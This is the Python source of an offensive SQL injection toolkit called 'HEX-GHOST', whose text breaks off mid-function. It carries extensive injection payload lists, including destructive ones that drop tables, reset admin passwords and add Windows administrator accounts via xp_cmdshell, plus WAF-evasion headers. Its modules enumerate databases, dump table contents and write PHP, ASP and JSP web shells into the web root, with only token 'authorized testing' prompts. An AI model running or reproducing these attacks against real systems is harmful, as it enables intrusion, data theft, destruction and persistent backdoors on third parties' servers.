#!/usr/bin/env python3
"""
HEX-GHOST SQLI Advanced Toolkit
Professional SQL Injection Framework with Ghost Theme
"""

import sys
import os
import time
import random
import json
import re
import socket
import threading
import queue
import requests
import urllib.parse
import urllib3
import hashlib
import base64
import argparse
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Color and UI
class Colors:
    RESET = "\033[0m"
    BLACK = "\033[30m"
    RED = "\033[31m"
    GREEN = "\033[32m"
    YELLOW = "\033[33m"
    BLUE = "\033[34m"
    MAGENTA = "\033[35m"
    CYAN = "\033[36m"
    WHITE = "\033[37m"
    BRIGHT_BLACK = "\033[90m"
    BRIGHT_RED = "\033[91m"
    BRIGHT_GREEN = "\033[92m"
    BRIGHT_YELLOW = "\033[93m"
    BRIGHT_BLUE = "\033[94m"
    BRIGHT_MAGENTA = "\033[95m"
    BRIGHT_CYAN = "\033[96m"
    BRIGHT_WHITE = "\033[97m"
    
    # Background colors
    BG_BLACK = "\033[40m"
    BG_RED = "\033[41m"
    BG_GREEN = "\033[42m"
    BG_YELLOW = "\033[43m"
    BG_BLUE = "\033[44m"
    BG_MAGENTA = "\033[45m"
    BG_CYAN = "\033[46m"
    BG_WHITE = "\033[47m"
    BG_BRIGHT_BLACK = "\033[100m"
    BG_BRIGHT_RED = "\033[101m"
    BG_BRIGHT_GREEN = "\033[102m"
    BG_BRIGHT_YELLOW = "\033[103m"
    BG_BRIGHT_BLUE = "\033[104m"
    BG_BRIGHT_MAGENTA = "\033[105m"
    BG_BRIGHT_CYAN = "\033[106m"
    BG_BRIGHT_WHITE = "\033[107m"
    
    # Styles
    BOLD = "\033[1m"
    DIM = "\033[2m"
    ITALIC = "\033[3m"
    UNDERLINE = "\033[4m"
    BLINK = "\033[5m"
    REVERSE = "\033[7m"
    HIDDEN = "\033[8m"

class HexGhost:
    def __init__(self):
        self.version = "2.0.0"
        self.author = "HEX Security Team"
        self.banner = f"""
{Colors.BRIGHT_CYAN}
\t\t    ██╗  ██╗███████╗██╗  ██╗    ██████╗ ██████╗  ██████╗ ███████╗████████╗
\t\t    ██║  ██║██╔════╝╚██╗██╔╝    ██╔══██╗██╔══██╗██╔═══██╗██╔════╝╚══██╔══╝
\t\t    ███████║█████╗   ╚███╔╝     ██║  ██║██████╔╝██║   ██║███████╗   ██║   
\t\t    ██╔══██║██╔══╝   ██╔██╗     ██║  ██║██╔══██╗██║   ██║╚════██║   ██║   
\t\t    ██║  ██║███████╗██╔╝ ██╗    ██████╔╝██║  ██║╚██████╔║███████║   ██║   
\t\t    ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝    ╚═════╝ ╚═╝  ╚═╝ ╚═════╝ ╚══════╝   ╚═╝   
{Colors.BRIGHT_MAGENTA}
\t\t         ░▒▓██████▓▒░ ░▒▓██████▓▒░ ░▒▓██████▓▒░ ░▒▓██████▓▒░
\t\t        ░▒▓█╔════╝▓▒░▒▓█╔════╝▓▒░▒▓█╔════╝▓▒░▒▓█╔════╝▓▒░
\t\t        ░▒▓█║░▒▓▒██▓▒░▒▓█║░██╗▒▓▒░▒▓█║░▒▓▒▓▒░▒▓█║░▒▓▒▓▒░
\t\t        ░▒▓█║░▓▒▓██▓▒░▒▓█║░╚████▒░▒▓█║░▓▒▓▒░▒▓█║░▓▒▓▒░
\t\t        ░▒▓╚██████▓▒░░▒▓╚████▒▓▒░░▒▓╚████▒▓▒░▒▓╚████▒▓▒░
\t\t         ░▒▓╚════▓▒░  ░▒▓╚════▓▒░  ░▒▓╚════▓▒░  ░▒▓╚════▓▒░
\t\t          ░▒▓████▓▒░   ░▒▓████▓▒░   ░▒▓████▓▒░   ░▒▓████▓▒░
{Colors.BRIGHT_CYAN}
\t\t        ════════════════════════════════════════════════════
\t\t           Advanced SQL Injection Framework v{self.version}
\t\t              For Educational & Authorized Testing
\t\t        ════════════════════════════════════════════════════
{Colors.RESET}
"""
        
        # SQL Injection payloads database
        self.payloads = {
            "error_based": [
                "'",
                "\"",
                "`",
                "' OR '1'='1",
                "' OR '1'='1'--",
                "' OR '1'='1'#",
                "' OR 1=1--",
                "' OR 1=1#",
                "' OR 1=1/*",
                "' UNION SELECT NULL--",
                "' UNION SELECT NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL--",
                "' AND 1=CONVERT(int, @@version)--",
                "' AND 1=CAST(@@version AS INT)--",
                "') OR ('1'='1",
                "' OR SLEEP(5)--",
                "' OR pg_sleep(5)--",
                "' OR benchmark(10000000,MD5(1))--",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)#",
            ],
            "union_based": [
                "' ORDER BY 1--",
                "' ORDER BY 2--",
                "' ORDER BY 3--",
                "' ORDER BY 4--",
                "' ORDER BY 5--",
                "' ORDER BY 6--",
                "' ORDER BY 7--",
                "' ORDER BY 8--",
                "' ORDER BY 9--",
                "' ORDER BY 10--",
                "' UNION SELECT NULL--",
                "' UNION SELECT NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL,NULL--",
                "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
                "' UNION SELECT 1,2,3,4,5--",
                "' UNION SELECT @@version,2,3--",
                "' UNION SELECT user(),2,3--",
                "' UNION SELECT database(),2,3--",
                "' UNION SELECT table_name,2,3 FROM information_schema.tables--",
                "' UNION SELECT column_name,2,3 FROM information_schema.columns--",
            ],
            "blind_based": [
                "' AND 1=1--",
                "' AND 1=2--",
                "' AND SLEEP(5)--",
                "' AND IF(1=1,SLEEP(5),0)--",
                "' AND IF(1=2,SLEEP(5),0)--",
                "' AND SELECT SUBSTRING(@@version,1,1)='5'--",
                "' AND ASCII(SUBSTRING((SELECT database()),1,1))>97--",
                "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
                "' AND (SELECT LENGTH(database()))>5--",
            ],
            "time_based": [
                "' OR SLEEP(5)--",
                "' OR pg_sleep(5)--",
                "' OR benchmark(10000000,MD5(1))--",
                "' OR (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' OR (SELECT COUNT(*) FROM information_schema.tables WHERE SLEEP(5))>0--",
                "' OR IF(1=1,SLEEP(5),0)--",
                "' OR IF(1=2,SLEEP(5),0)--",
            ],
            "bypass_waf": [
                "' /*!50000OR*/ '1'='1",
                "' /*!50000OR*/ 1=1--",
                "' /**/OR/**/'1'='1",
                "' /*!50000UNION*/ /*!50000SELECT*/ 1,2,3--",
                "' /*!50000UNION*/ /*!50000SELECT*/ @@version,2,3--",
                "'%09OR%091=1--",
                "'%0AOR%0A1=1--",
                "'%0DOR%0D1=1--",
                "'%20OR%201=1--",
                "'%2BOR%2B1=1--",
                "'%23OR%231=1--",
                "'%25OR%251=1--",
                "' /*!50000UNION*/+/*!50000SELECT*/+1,2,concat(@@version),4--",
                "' /*!50000UNION*/ /*!50000SELECT*/ 1,2,'<?php system($_GET[cmd]); ?>',4,5 INTO OUTFILE '/var/www/html/shell.php'--",
            ],
            "advanced": [
                "' UNION SELECT 1,load_file('/etc/passwd'),3,4--",
                "' UNION SELECT 1,2,3,4 INTO OUTFILE '/tmp/test.txt'--",
                "' UNION SELECT NULL,@@version,user(),database()--",
                "'; DROP TABLE users;--",
                "'; UPDATE users SET password='hacked' WHERE username='admin';--",
                "'; INSERT INTO users (username,password) VALUES ('hacker','pwned');--",
                "' OR 1=1; EXEC xp_cmdshell('net user hacker P@ssw0rd /add');--",
                "' OR 1=1; EXEC xp_cmdshell('net localgroup administrators hacker /add');--",
                "' UNION SELECT 1,password,email FROM users--",
                "' UNION SELECT 1,column_name,table_name FROM information_schema.columns WHERE table_schema=database()--",
            ]
        }
        
        # Headers for WAF bypass
        self.headers_list = [
            {
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1'
            },
            {
                'User-Agent': 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'X-Forwarded-For': '127.0.0.1'
            },
            {
                'User-Agent': 'Googlebot/2.1 (+http://www.google.com/bot.html)',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate',
                'Connection': 'keep-alive',
                'Referer': 'https://www.google.com/'
            }
        ]
        
        self.target_url = ""
        self.vulnerable_params = []
        self.injection_type = ""
        self.current_db = ""
        self.current_user = ""
        self.tables = []
        self.columns = []
        self.data_dumped = []

    def clear_screen(self):
        os.system('clear' if os.name == 'posix' else 'cls')

    def print_banner(self):
        self.clear_screen()
        print(self.banner)

    def print_status(self, message, status="info"):
        timestamp = datetime.now().strftime("%H:%M:%S")
        if status == "info":
            print(f"{Colors.BRIGHT_CYAN}[{timestamp}] {Colors.BRIGHT_WHITE}[*]{Colors.RESET} {message}")
        elif status == "success":
            print(f"{Colors.BRIGHT_CYAN}[{timestamp}] {Colors.BRIGHT_GREEN}[+]{Colors.RESET} {message}")
        elif status == "error":
            print(f"{Colors.BRIGHT_CYAN}[{timestamp}] {Colors.BRIGHT_RED}[-]{Colors.RESET} {message}")
        elif status == "warning":
            print(f"{Colors.BRIGHT_CYAN}[{timestamp}] {Colors.BRIGHT_YELLOW}[!]{Colors.RESET} {message}")
        elif status == "debug":
            print(f"{Colors.BRIGHT_CYAN}[{timestamp}] {Colors.BRIGHT_MAGENTA}[#]{Colors.RESET} {message}")

    def print_menu(self):
        menu = f"""
{Colors.BRIGHT_CYAN}╔══════════════════════════════════════════════════════════════════════════════╗{Colors.RESET}
{Colors.BRIGHT_CYAN}║                           {Colors.BRIGHT_MAGENTA}HEX-GHOST SQLI MAIN MENU{Colors.BRIGHT_CYAN}                              ║{Colors.RESET}
{Colors.BRIGHT_CYAN}╠══════════════════════════════════════════════════════════════════════════════╣{Colors.RESET}
{Colors.BRIGHT_CYAN}║                                                                              ║{Colors.RESET}
{Colors.BRIGHT_WHITE}║   {Colors.BRIGHT_GREEN}[1]{Colors.BRIGHT_WHITE}  Target Configuration & Scanning                            {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[2]{Colors.BRIGHT_WHITE}  Automated SQL Injection Testing                            {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[3]{Colors.BRIGHT_WHITE}  Database Enumeration & Exploitation                        {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[4]{Colors.BRIGHT_WHITE}  Advanced Union-Based Attacks                               {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[5]{Colors.BRIGHT_WHITE}  Blind SQL Injection (Time/Boolean)                         {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[6]{Colors.BRIGHT_WHITE}  WAF Bypass & Advanced Payloads                             {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[7]{Colors.BRIGHT_WHITE}  Data Extraction & Dumping                                  {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[8]{Colors.BRIGHT_WHITE}  Shell Upload & Post-Exploitation                           {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[9]{Colors.BRIGHT_WHITE}  Multi-threaded Mass Scanner                               {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[10]{Colors.BRIGHT_WHITE} Settings & Configuration                                  {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[11]{Colors.BRIGHT_WHITE} Generate SQLi Reports                                      {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║   {Colors.BRIGHT_GREEN}[0]{Colors.BRIGHT_WHITE}  Exit HEX-GHOST                                            {Colors.BRIGHT_CYAN}║{Colors.RESET}
{Colors.BRIGHT_CYAN}║                                                                              ║{Colors.RESET}
{Colors.BRIGHT_CYAN}╚══════════════════════════════════════════════════════════════════════════════╝{Colors.RESET}
"""
        print(menu)

    def get_input(self, prompt):
        return input(f"{Colors.BRIGHT_YELLOW}[?]{Colors.RESET} {prompt}: ")

    def test_url(self, url):
        try:
            headers = random.choice(self.headers_list)
            response = requests.get(url, headers=headers, timeout=10, verify=False)
            return response.status_code == 200
        except:
            return False

    def module_target_config(self):
        self.print_status("Target Configuration Module", "info")
        self.target_url = self.get_input("Enter target URL (e.g., http://example.com/page.php?id=1)")
        
        if not self.target_url:
            self.print_status("No URL provided", "error")
            return
        
        self.print_status(f"Testing connection to {self.target_url}", "info")
        
        if self.test_url(self.target_url):
            self.print_status("Target is accessible", "success")
            
            # Parse parameters
            parsed_url = urllib.parse.urlparse(self.target_url)
            query_params = urllib.parse.parse_qs(parsed_url.query)
            
            if query_params:
                self.print_status(f"Found {len(query_params)} parameter(s)", "success")
                for param in query_params.keys():
                    self.print_status(f"Parameter: {param}", "info")
                    self.vulnerable_params.append(param)
            else:
                self.print_status("No GET parameters found", "warning")
                post_check = self.get_input("Check for POST parameters? (y/n)")
                if post_check.lower() == 'y':
                    post_params = self.get_input("Enter POST parameter names (comma-separated)")
                    if post_params:
                        params = [p.strip() for p in post_params.split(',')]
                        self.vulnerable_params.extend(params)
                        self.print_status(f"Added {len(params)} POST parameter(s)", "success")
        else:
            self.print_status("Target is not accessible", "error")

    def module_automated_testing(self):
        if not self.target_url:
            self.print_status("No target configured", "error")
            return
        
        self.print_status("Starting automated SQL injection testing", "info")
        
        parsed_url = urllib.parse.urlparse(self.target_url)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        query_params = urllib.parse.parse_qs(parsed_url.query)
        
        if not query_params:
            self.print_status("No parameters to test", "warning")
            return
        
        for param in query_params.keys():
            self.print_status(f"Testing parameter: {param}", "info")
            
            for payload_type, payloads in self.payloads.items():
                for i, payload in enumerate(payloads[:10]):  # Test first 10 of each type
                    test_params = query_params.copy()
                    test_params[param] = payload
                    
                    test_query = urllib.parse.urlencode(test_params, doseq=True)
                    test_url = f"{base_url}?{test_query}"
                    
                    try:
                        headers = random.choice(self.headers_list)
                        start_time = time.time()
                        response = requests.get(test_url, headers=headers, timeout=5, verify=False)
                        elapsed = time.time() - start_time
                        
                        # Check for SQL error patterns
                        error_patterns = [
                            r"SQL syntax.*MySQL",
                            r"Warning.*mysql",
                            r"MySQLSyntaxErrorException",
                            r"valid MySQL result",
                            r"PostgreSQL.*ERROR",
                            r"Warning.*pg",
                            r"SQLite.*error",
                            r"SQLite3.*error",
                            r"Microsoft.*ODBC",
                            r"ODBC.*Driver",
                            r"SQL Server.*Driver",
                            r"Unclosed quotation mark",
                            r"Syntax error.*SQL",
                            r"Unexpected token",
                            r"ORDER BY",
                            r"UNION",
                            r"SELECT.*FROM",
                            r"INSERT INTO",
                            r"DELETE FROM",
                            r"UPDATE.*SET",
                        ]
                        
                        vulnerable = False
                        for pattern in error_patterns:
                            if re.search(pattern, response.text, re.IGNORECASE):
                                vulnerable = True
                                break
                        
                        # Time-based detection
                        if elapsed > 4 and payload_type in ["time_based", "blind_based"]:
                            vulnerable = True
                        
                        if vulnerable:
                            self.print_status(f"VULNERABLE! Parameter: {param}, Type: {payload_type}, Payload: {payload}", "success")
                            self.injection_type = payload_type
                            return
                        
                    except requests.exceptions.Timeout:
                        if payload_type in ["time_based", "blind_based"]:
                            self.print_status(f"TIME-BASED VULNERABILITY DETECTED! Parameter: {param}", "success")
                            self.injection_type = "time_based"
                            return
                    except:
                        continue
        
        self.print_status("No SQL injection vulnerabilities detected", "warning")

    def module_database_enumeration(self):
        if not self.target_url or not self.injection_type:
            self.print_status("Target not configured or no vulnerability found", "error")
            return
        
        self.print_status("Starting database enumeration", "info")
        
        # Get database version
        version_payloads = [
            "' UNION SELECT @@version,2,3--",
            "' UNION SELECT version(),2,3--",
            "' UNION SELECT banner,2,3 FROM v$version--",
        ]
        
        for payload in version_payloads:
            try:
                test_url = self.target_url.replace("=1", f"={payload}")
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                
                # Extract version from response
                version_patterns = [
                    r"\d+\.\d+\.\d+",
                    r"MySQL \d+",
                    r"PostgreSQL \d+",
                    r"SQLite \d+",
                    r"Microsoft SQL Server \d+",
                ]
                
                for pattern in version_patterns:
                    match = re.search(pattern, response.text)
                    if match:
                        self.print_status(f"Database Version: {match.group()}", "success")
                        break
                        
            except:
                continue
        
        # Get current user
        user_payloads = [
            "' UNION SELECT user(),2,3--",
            "' UNION SELECT current_user,2,3--",
            "' UNION SELECT system_user,2,3--",
        ]
        
        for payload in user_payloads:
            try:
                test_url = self.target_url.replace("=1", f"={payload}")
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                
                user_pattern = r"root|admin|dbo|sa|postgres"
                match = re.search(user_pattern, response.text, re.IGNORECASE)
                if match:
                    self.current_user = match.group()
                    self.print_status(f"Current User: {self.current_user}", "success")
                    break
                    
            except:
                continue
        
        # Get current database
        db_payloads = [
            "' UNION SELECT database(),2,3--",
            "' UNION SELECT db_name(),2,3--",
        ]
        
        for payload in db_payloads:
            try:
                test_url = self.target_url.replace("=1", f"={payload}")
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                
                db_pattern = r"\w+"
                lines = response.text.split('\n')
                for line in lines:
                    if len(line) < 50 and re.match(r'^\w+$', line.strip()):
                        self.current_db = line.strip()
                        self.print_status(f"Current Database: {self.current_db}", "success")
                        break
                        
            except:
                continue
        
        if self.current_db:
            # Extract tables
            self.print_status("Extracting database tables...", "info")
            tables_payload = f"' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema=database()--"
            
            try:
                test_url = self.target_url.replace("=1", f"={tables_payload}")
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=10, verify=False)
                
                # Simple table extraction
                table_pattern = r'<td>(\w+)</td>|>(\w+)<|\[(\w+)\]'
                matches = re.findall(table_pattern, response.text)
                
                for match in matches:
                    for group in match:
                        if group and len(group) > 2 and group not in self.tables:
                            self.tables.append(group)
                
                self.print_status(f"Found {len(self.tables)} tables", "success")
                for i, table in enumerate(self.tables[:20]):  # Show first 20 tables
                    self.print_status(f"  [{i+1}] {table}", "info")
                    
            except:
                self.print_status("Failed to extract tables", "error")

    def module_union_attacks(self):
        self.print_status("Union-Based SQL Injection Attacks", "info")
        
        if not self.target_url:
            self.print_status("No target configured", "error")
            return
        
        # Find number of columns
        self.print_status("Finding number of columns...", "info")
        
        for i in range(1, 20):
            order_payload = f"' ORDER BY {i}--"
            try:
                test_url = self.target_url.replace("=1", f"={order_payload}")
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                
                error_patterns = [r"Unknown column", r"ORDER BY", r"invalid column"]
                vulnerable = False
                for pattern in error_patterns:
                    if re.search(pattern, response.text, re.IGNORECASE):
                        vulnerable = True
                        break
                
                if vulnerable:
                    self.print_status(f"Number of columns: {i-1}", "success")
                    column_count = i - 1
                    
                    # Test union injection
                    union_select = "1"
                    for j in range(2, column_count + 1):
                        union_select += f",{j}"
                    
                    union_payload = f"' UNION SELECT {union_select}--"
                    test_url = self.target_url.replace("=1", f"={union_payload}")
                    response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                    
                    if response.status_code == 200:
                        self.print_status("Union injection successful!", "success")
                        
                        # Extract data from vulnerable columns
                        for col in range(1, column_count + 1):
                            test_payload = f"' UNION SELECT NULL"
                            for j in range(1, column_count + 1):
                                if j == col:
                                    test_payload += f",@@version"
                                else:
                                    test_payload += f",NULL"
                            test_payload += "--"
                            
                            test_url = self.target_url.replace("=1", f"={test_payload}")
                            response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                            
                            # Try to extract visible data
                            if "MySQL" in response.text or "SQL" in response.text:
                                self.print_status(f"Column {col} is injectable and visible", "success")
                                break
                    
                    break
                    
            except:
                continue

    def module_blind_sqli(self):
        self.print_status("Blind SQL Injection Module", "info")
        
        if not self.target_url:
            self.print_status("No target configured", "error")
            return
        
        target_param = self.get_input("Enter vulnerable parameter name")
        
        if not target_param:
            self.print_status("No parameter specified", "error")
            return
        
        self.print_status("Starting Boolean-based blind SQL injection", "info")
        
        # Test for boolean-based
        true_test = f"' AND 1=1--"
        false_test = f"' AND 1=2--"
        
        parsed_url = urllib.parse.urlparse(self.target_url)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
        query_params = urllib.parse.parse_qs(parsed_url.query)
        
        if target_param in query_params:
            # Test true condition
            query_params[target_param] = true_test
            true_url = f"{base_url}?{urllib.parse.urlencode(query_params, doseq=True)}"
            
            # Test false condition
            query_params[target_param] = false_test
            false_url = f"{base_url}?{urllib.parse.urlencode(query_params, doseq=True)}"
            
            try:
                true_response = requests.get(true_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                false_response = requests.get(false_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                
                if len(true_response.text) != len(false_response.text):
                    self.print_status("Boolean-based blind SQLi detected!", "success")
                    
                    # Extract database name character by character
                    self.print_status("Attempting to extract database name...", "info")
                    
                    db_name = ""
                    for position in range(1, 50):
                        found_char = None
                        
                        # Test ASCII characters
                        for ascii_val in range(32, 127):
                            payload = f"' AND ASCII(SUBSTRING(database(),{position},1))={ascii_val}--"
                            query_params[target_param] = payload
                            test_url = f"{base_url}?{urllib.parse.urlencode(query_params, doseq=True)}"
                            
                            response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                            
                            if len(response.text) == len(true_response.text):
                                found_char = chr(ascii_val)
                                db_name += found_char
                                self.print_status(f"Found: {db_name}", "debug")
                                break
                        
                        if not found_char:
                            break
                    
                    if db_name:
                        self.print_status(f"Database name: {db_name}", "success")
                        
            except:
                self.print_status("Error testing blind SQLi", "error")
        
        # Time-based blind SQLi
        self.print_status("Testing time-based blind SQL injection", "info")
        
        time_payload = f"' OR SLEEP(5)--"
        if target_param in query_params:
            query_params[target_param] = time_payload
            test_url = f"{base_url}?{urllib.parse.urlencode(query_params, doseq=True)}"
            
            try:
                start_time = time.time()
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=10, verify=False)
                elapsed = time.time() - start_time
                
                if elapsed >= 5:
                    self.print_status("Time-based blind SQLi detected!", "success")
                    
            except requests.exceptions.Timeout:
                self.print_status("Time-based blind SQLi detected (timeout)!", "success")
            except:
                self.print_status("Error testing time-based SQLi", "error")

    def module_waf_bypass(self):
        self.print_status("WAF Bypass Techniques Module", "info")
        
        bypass_techniques = [
            "URL Encoding: %20, %09, %0A, %0D",
            "Double URL Encoding: %2520, %2509",
            "Unicode Encoding: %u0020, %u0009",
            "Case Variation: SeLeCt, sElEcT",
            "SQL Comments: /*!50000SELECT*/",
            "Inline Comments: SELECT/*comment*/FROM",
            "White Space Alternatives: %20, %09, %0A, %0D, %0C, %0B",
            "Parameter Pollution: ?id=1&id=2 UNION SELECT",
            "HTTP Parameter Contamination: ?id=1;SELECT",
            "Chunked Transfer Encoding",
            "JSON Encoding",
            "XML Encoding",
            "Hex Encoding: 0xSELECT",
            "Base64 Encoding",
        ]
        
        self.print_status("Available WAF Bypass Techniques:", "info")
        for i, technique in enumerate(bypass_techniques, 1):
            self.print_status(f"  [{i}] {technique}", "info")
        
        # Test specific bypass payloads
        if self.target_url:
            test_payloads = [
                "%2527%2520OR%25201%253D1--",
                "%55%4e%49%4f%4e %53%45%4c%45%43%54",
                "id=1/*!50000UnIoN*/+/*!50000SeLeCt*/+1,2,3--",
                "id=1+UnIoN+SeLeCt+1,2,3--",
                "id=1+un/**/ion+sel/**/ect+1,2,3--",
                "id=1+%0Aunion%0Aselect%0A1,2,3--",
                "id=1+%09union%09select%09@@version,2,3--",
            ]
            
            self.print_status("Testing bypass payloads...", "info")
            
            parsed_url = urllib.parse.urlparse(self.target_url)
            base_url = f"{parsed_url.scheme}://{parsed_url.netloc}{parsed_url.path}"
            query_params = urllib.parse.parse_qs(parsed_url.query)
            
            if query_params:
                param_name = list(query_params.keys())[0]
                
                for payload in test_payloads:
                    query_params[param_name] = payload
                    test_url = f"{base_url}?{urllib.parse.urlencode(query_params, doseq=True)}"
                    
                    try:
                        response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=5, verify=False)
                        
                        if response.status_code == 200:
                            error_patterns = [r"SQL", r"MySQL", r"PostgreSQL", r"Syntax"]
                            for pattern in error_patterns:
                                if re.search(pattern, response.text, re.IGNORECASE):
                                    self.print_status(f"Bypass successful with payload: {payload[:50]}...", "success")
                                    break
                                    
                    except:
                        continue

    def module_data_extraction(self):
        self.print_status("Data Extraction Module", "info")
        
        if not self.current_db or not self.tables:
            self.print_status("No database/tables enumerated", "error")
            return
        
        self.print_status(f"Available tables in '{self.current_db}':", "info")
        for i, table in enumerate(self.tables[:10]):
            self.print_status(f"  [{i+1}] {table}", "info")
        
        table_choice = self.get_input("Select table to dump (number or name)")
        
        selected_table = None
        if table_choice.isdigit():
            idx = int(table_choice) - 1
            if 0 <= idx < len(self.tables):
                selected_table = self.tables[idx]
        else:
            if table_choice in self.tables:
                selected_table = table_choice
        
        if not selected_table:
            self.print_status("Invalid table selection", "error")
            return
        
        self.print_status(f"Dumping data from table: {selected_table}", "info")
        
        # First, get columns
        columns_payload = f"' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='{selected_table}' AND table_schema=database()--"
        
        try:
            test_url = self.target_url.replace("=1", f"={columns_payload}")
            response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=10, verify=False)
            
            # Extract column names
            column_pattern = r'<td>(\w+)</td>|>(\w+)<|\[(\w+)\]'
            matches = re.findall(column_pattern, response.text)
            
            extracted_columns = []
            for match in matches:
                for group in match:
                    if group and len(group) > 1 and group not in extracted_columns:
                        extracted_columns.append(group)
            
            if extracted_columns:
                self.print_status(f"Found {len(extracted_columns)} columns:", "success")
                columns_str = ", ".join(extracted_columns)
                self.print_status(f"Columns: {columns_str}", "info")
                
                # Build SELECT query
                select_query = "CONCAT("
                for i, col in enumerate(extracted_columns):
                    if i > 0:
                        select_query += ",' | ',"
                    select_query += col
                select_query += ")"
                
                # Dump data
                dump_payload = f"' UNION SELECT {select_query},2,3 FROM {selected_table}--"
                test_url = self.target_url.replace("=1", f"={dump_payload}")
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=10, verify=False)
                
                # Extract data rows
                data_pattern = r'<td>(.*?)</td>|>(.*?)<'
                data_matches = re.findall(data_pattern, response.text)
                
                self.print_status(f"Data from {selected_table}:", "success")
                for match in data_matches:
                    for group in match:
                        if group and len(group.strip()) > 0:
                            self.print_status(f"  {group.strip()}", "info")
                            self.data_dumped.append(f"{selected_table}: {group.strip()}")
                
                self.print_status(f"Dumped {len(data_matches)} rows", "success")
                
        except Exception as e:
            self.print_status(f"Error dumping data: {str(e)}", "error")

    def module_shell_upload(self):
        self.print_status("Shell Upload Module", "warning")
        self.print_status("WARNING: This module is for authorized testing only!", "warning")
        
        confirm = self.get_input("Do you have authorization to upload shells? (y/n)")
        if confirm.lower() != 'y':
            self.print_status("Shell upload cancelled", "info")
            return
        
        shell_type = self.get_input("Select shell type: [1] PHP, [2] ASP, [3] JSP")
        
        shells = {
            '1': "<?php system($_GET['cmd']); ?>",
            '2': "<% eval request(\"cmd\") %>",
            '3': "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>"
        }
        
        shell_code = shells.get(shell_type, shells['1'])
        
        # Try different upload techniques
        upload_payloads = [
            f"' UNION SELECT '{shell_code}',2,3 INTO OUTFILE '/var/www/html/shell.php'--",
            f"' UNION SELECT '{shell_code}',2,3 INTO DUMPFILE '/var/www/html/shell.php'--",
            f"'; <?php system($_GET['cmd']); ?> --",
        ]
        
        self.print_status("Attempting shell upload...", "info")
        
        parsed_url = urllib.parse.urlparse(self.target_url)
        base_url = f"{parsed_url.scheme}://{parsed_url.netloc}"
        
        for payload in upload_payloads:
            try:
                test_url = self.target_url.replace("=1", f"={payload}")
                response = requests.get(test_url, headers=random.choice(self.headers_list), timeout=10, verify=False)
                
                if response.status_code == 200:
                    # Test if shell was uploaded
                    shell_url = f"{base_url}/shell.php"
                    test_response = requests.get(shell_url, timeout=5, verify=False)
                    
                    if test_response.status_code == 200:
                        self.print_status(f"Shell uploaded successfully: {shell_url}", "success")
                        self.print_status(f"Usage: {shell_url}?cmd=whoami", "info")
                        break
                        
            except:
                continue
        
        self.print_status("Alternative: Writing PHP shell via UNION", "info")
        
        # Alternative technique
        php_shell = "<?php if(isset($_GET['cmd'])){system($_GET['cmd']);}?>"
